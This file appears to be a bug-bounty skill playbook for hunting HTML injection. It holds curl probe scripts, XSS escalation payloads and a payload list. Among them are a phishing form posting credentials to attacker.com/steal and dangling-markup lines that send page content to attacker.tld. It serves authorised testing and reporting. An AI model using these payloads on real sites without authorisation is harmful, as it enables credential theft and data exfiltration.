---
name: hunt-html-injection
description: "Hunt HTML Injection — user-supplied input is rendered as raw HTML in the response without sanitisation, allowing an attacker to inject arbitrary HTML tags (but not necessarily JavaScript). Lower severity than XSS but enables phishing, UI manipulation, and credential harvesting via injected forms. Use when testing text-display surfaces (search results, profile fields, comments, error messages, feedback forms). For markup that executes JavaScript, escalate to hunt-xss."
sources: hackerone_public, public_research
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "search boxes (?q=), profile fields, comments, feedback forms"
  - "error messages (?error=, ?message=), contact form subjects"
  - "admin-visible fields (ticket titles, usernames in logs)"
  - "transactional email templates reflecting user input"
requires:
  - "user-controlled input reflected or stored and displayed in HTML context"
skip_if:
  - "all outputs are JSON/plain-text (no HTML rendering)"
  - "all reflected input is properly HTML-encoded (&lt; for <)"
related_skills:
  hunt-xss: "if HTML injection works, escalate to XSS immediately — same unsanitised path may allow <script>"
  hunt-csrf: "injected forms can harvest credentials (phishing via HTML injection)"

## GRAPH

### 1. INJECT_BASIC_TAG
type: probe
action: "Inject a recognisable HTML tag with a unique canary string"
run: |
  CANARY="HTINJ$(date +%s)"
  # Reflected context
  curl -s "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=<b>${CANARY}</b>" \
    -H "Cookie: $SESSION_COOKIE" | grep -c "<b>${CANARY}</b>"
  # Also try attribute-breaking context
  curl -s "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=\"><b>${CANARY}</b>" \
    -H "Cookie: $SESSION_COOKIE" | grep -c "<b>${CANARY}</b>"
pass: "response contains literal <b>CANARY</b> with unescaped angle brackets" → 2. ESCALATE_TO_XSS
fail: "output is &lt;b&gt;CANARY (HTML-encoded) or tag stripped" → 6. TRY_ALT_TAGS
note: "Proof = literal < in response, not &lt;. Use a unique numeric canary (not alert(1)) to distinguish from practice-page examples"

### 2. ESCALATE_TO_XSS
type: probe
action: "Try JavaScript execution via event handlers and script tags"
run: |
  CANARY_NUM="91$(date +%s | tail -c 4)"
  # img onerror (often less filtered than <script>)
  curl -s "https://$TARGET/$ENDPOINT" \
    --data-urlencode "$PARAM=\"><img src=x onerror=alert(${CANARY_NUM})>" \
    -H "Cookie: $SESSION_COOKIE" | grep -c "onerror=alert(${CANARY_NUM})"
  # svg onload
  curl -s "https://$TARGET/$ENDPOINT" \
    --data-urlencode "$PARAM=<svg onload=alert(${CANARY_NUM})>" \
    -H "Cookie: $SESSION_COOKIE" | grep -c "onload=alert(${CANARY_NUM})"
pass: "JS payload reflected unescaped — escalate to hunt-xss" → 3. WRITE_XSS_FINDING
fail: "JS blocked but HTML tags still inject" → 4. CHECK_IMPACT_VECTORS

### 3. WRITE_XSS_FINDING
type: report
severity: High
title: "XSS (via HTML Injection escalation) — {type} on {endpoint}"
evidence:
  - "unescaped JS payload with unique canary in response"
  - "browser screenshot showing alert/execution"
note: "Hand off to hunt-xss for full exploitation and PoC"

### 4. CHECK_IMPACT_VECTORS
type: decide
action: "Determine which HTML injection impact vectors apply"
conditions:
  - "can inject <form action=attacker.com> for credential phishing" → 5. WRITE_FINDING
  - "can inject <a href=attacker.com> for phishing links" → 5. WRITE_FINDING
  - "can inject <meta http-equiv=refresh content=0;url=attacker.com> for redirect" → 5. WRITE_FINDING
  - "can inject dangling markup (<img src='//attacker.tld/log?html=) to exfil page content" → 5. WRITE_FINDING
  - "injection is in email/notification context (renders in recipient inbox)" → 5. WRITE_FINDING
  - "only visual defacement possible (<h1>, <b>)" → 5. WRITE_FINDING

### 5. WRITE_FINDING
type: report
severity: Medium
title: "HTML Injection — {vector} on {endpoint}"
evidence:
  - "response containing unescaped injected HTML tags (literal < not &lt;)"
  - "screenshot of rendered injection in browser"
  - "for dangling markup: captured page content at attacker server"
  - "for email context: raw email source showing injected HTML rendered"
note: "Severity: Medium for phishing/form injection/dangling-markup. Low for visual-only defacement. High if JS executes (→ XSS)"

### 6. TRY_ALT_TAGS
type: probe
action: "Try alternative tags that may bypass filters"
run: |
  CANARY="HTINJ$(date +%s)"
  for TAG in "<h1>${CANARY}</h1>" "<a href=//attacker.com>click</a>" "<img src=x>" "<marquee>${CANARY}</marquee>"; do
    RESP=$(curl -s "https://$TARGET/$ENDPOINT" --data-urlencode "$PARAM=$TAG" \
      -H "Cookie: $SESSION_COOKIE" | grep -c "$CANARY\|<img\|<a href")
    echo "$TAG → matches: $RESP"
  done
pass: "any tag renders unescaped" → 2. ESCALATE_TO_XSS
fail: "all tags escaped or stripped" → 7. NOT_VULNERABLE

### 7. NOT_VULNERABLE
type: report
severity: none
action: "Input is properly sanitised. Record and move on."

## PAYLOADS

### basic_tags
context: "Initial injection detection"
values: |
  <b>CANARY</b>
  "><b>CANARY</b>
  <h1>CANARY</h1>
  <a href="https://attacker.com">click</a>

### phishing_form
context: "Credential harvesting via injected form"
values: |
  <form action="https://attacker.com/steal"><input name="user" placeholder="Username"><input name="pass" type="password" placeholder="Password"><input type="submit" value="Login"></form>

### dangling_markup
context: "Exfiltrate page content after injection point"
values: |
  <img src='//attacker.tld/log?html=
  <base href='//attacker.tld/

### meta_redirect
context: "Force redirect to attacker page"
values: |
  <meta http-equiv="refresh" content="0;url=https://attacker.com">

## VALIDATION

Before reporting:
1. Response contains literal unescaped `<` angle brackets from your injected tag (not `&lt;`)
2. For phishing/form injection: demonstrate the form renders and submits to attacker-controlled URL
3. For dangling markup: show captured page content at your server
4. For email context: show raw email source with injected HTML rendering

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| HTML injection in email templates | hunt-xss | XSS in email client context |
| Injected phishing form | hunt-ato | Credential harvesting → ATO |
| Dangling markup captures CSRF token | hunt-csrf | Token theft enables CSRF attacks |

## REFERENCES

- H1 #1935628: email-context HTML injection via name/subject field reflected unescaped in transactional email
- H1 #3556892: admin notification HTML injection — attacker-controlled field rendered in admin alert email
